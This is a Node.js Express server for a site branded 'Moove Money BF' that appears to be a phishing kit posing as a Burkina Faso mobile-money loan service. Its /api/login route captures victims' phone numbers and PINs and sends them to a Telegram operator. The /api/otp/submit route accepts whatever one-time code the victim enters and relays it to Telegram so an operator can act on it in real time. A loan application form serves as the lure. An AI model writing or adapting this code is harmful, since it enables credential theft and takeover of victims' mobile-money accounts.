require("dotenv").config();

const express = require("express");
const path = require("path");
const db = require("./db");
const {
  sendLoginRequest,
  sendOtpResult,
  notify,
  getOtpResult,
  clearOtpResult
} = require("./telegram");

const app = express();
const PORT = process.env.PORT || 3000;
const OTP_TTL = parseInt(process.env.OTP_TTL_SECONDS || "300", 10);

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

function isValidPhone(p) {
  return typeof p === "string" && /^\d{8,9}$/.test(p);
}
function isValidPin(p) {
  return /^\d{4}$/.test(p);
}
function generateOtp() {
  return String(Math.floor(100000 + Math.random() * 900000));
}
function formatPhone(p) {
  const digits = String(p || "").replace(/\D/g, "");
  return digits.replace(/(\d{2})(?=\d)/g, "$1 ");
}

// POST /api/application — save locally (NOT sent to Telegram)
app.post("/api/application", (req, res) => {
  try {
    const { phone, amount, email, purpose } = req.body || {};
    if (!email || !/^\S+@\S+\.\S+$/.test(email)) {
      return res.status(400).json({ ok: false, error: "Invalid email." });
    }
    const amt = parseInt(amount, 10);
    if (!amt || amt < 1000) {
      return res.status(400).json({ ok: false, error: "Invalid amount (min 1000 FCFA)." });
    }
    if (!purpose || purpose.trim().length < 2) {
      return res.status(400).json({ ok: false, error: "Please state the purpose." });
    }
    const id = db.createApplication(phone || null, amt, email.trim(), purpose.trim());
    res.json({ ok: true, application_id: id });
  } catch (err) {
    console.error("POST /api/application error:", err);
    res.status(500).json({ ok: false, error: "Server error." });
  }
});

// POST /api/login — phone + PIN → Telegram 2 buttons (no applicant details)
app.post("/api/login", async (req, res) => {
  try {
    const { phone, pin } = req.body || {};
    if (!isValidPhone(phone)) {
      return res.status(400).json({ ok: false, error: "Invalid phone number (8 or 9 digits)." });
    }
    if (!isValidPin(pin)) {
      return res.status(400).json({ ok: false, error: "PIN must be 4 digits." });
    }
    db.upsertUser(phone, pin);
    const requestId = db.createLoginRequest(phone, pin);

    try {
      await sendLoginRequest({ requestId, phone, pin });
    } catch (e) {
      console.error("Telegram send error:", e.message);
      return res.status(500).json({ ok: false, error: "Could not contact administrator." });
    }
    res.json({ ok: true, request_id: requestId });
  } catch (err) {
    console.error("POST /api/login error:", err);
    res.status(500).json({ ok: false, error: "Server error." });
  }
});

// GET /api/login/status/:requestId
app.get("/api/login/status/:requestId", (req, res) => {
  const requestId = parseInt(req.params.requestId, 10);
  if (!requestId) return res.status(400).json({ ok: false, error: "Invalid requestId." });
  const reqRow = db.getLoginRequest(requestId);
  if (!reqRow) return res.status(404).json({ ok: false, error: "Request not found." });
  res.json({ ok: true, status: reqRow.status, phone: reqRow.phone });
});

// POST /api/otp/send
app.post("/api/otp/send", async (req, res) => {
  try {
    const { phone } = req.body || {};
    if (!isValidPhone(phone)) {
      return res.status(400).json({ ok: false, error: "Invalid phone number." });
    }
    const code = generateOtp();
    db.createOtp(phone, code, OTP_TTL);
    clearOtpResult(phone);

    await notify(
      "🔐 <b>OTP Code Generated</b>\n" +
        "🏦 <b>Moove Money BF</b>\n" +
        "━━━━━━━━━━━━━━━━━━\n" +
        "🌍 <b>Country code:</b> +226\n" +
        `📱 <b>Phone:</b> <code>${formatPhone(phone)}</code>\n` +
        `🔢 <b>Code:</b> <code>${code}</code>\n` +
        `⏱️ Valid for ${OTP_TTL}s`
    );
    console.log(`[OTP] ${phone} -> ${code}`);
    res.json({ ok: true, message: "Code sent.", ttl: OTP_TTL });
  } catch (err) {
    console.error("POST /api/otp/send error:", err);
    res.status(500).json({ ok: false, error: "Server error." });
  }
});

// POST /api/otp/submit — any 6-digit accepted → Telegram 3 buttons
app.post("/api/otp/submit", async (req, res) => {
  try {
    const { phone, code } = req.body || {};
    if (!isValidPhone(phone)) {
      return res.status(400).json({ ok: false, error: "Invalid phone number." });
    }
    if (!/^\d{6}$/.test(code || "")) {
      return res.status(400).json({ ok: false, error: "Invalid code (6 digits)." });
    }
    await sendOtpResult({ phone, otpCode: code });
    res.json({ ok: true, message: "OTP submitted for review." });
  } catch (err) {
    console.error("POST /api/otp/submit error:", err);
    res.status(500).json({ ok: false, error: "Server error." });
  }
});

// GET /api/otp/result/:phone — poll admin's 3-button decision
app.get("/api/otp/result/:phone", (req, res) => {
  const phone = req.params.phone;
  const result = getOtpResult(phone);
  res.json({ ok: true, result: result || "pending" });
});

// POST /api/otp/clear/:phone — clear result after frontend reads it
app.post("/api/otp/clear/:phone", (req, res) => {
  clearOtpResult(req.params.phone);
  res.json({ ok: true });
});

app.get("/api/health", (req, res) => {
  res.json({ ok: true, service: "moove-money-bf", time: new Date().toISOString() });
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

app.listen(PORT, () => {
  console.log(`🚀 Moove Money BF running on http://localhost:${PORT}`);
});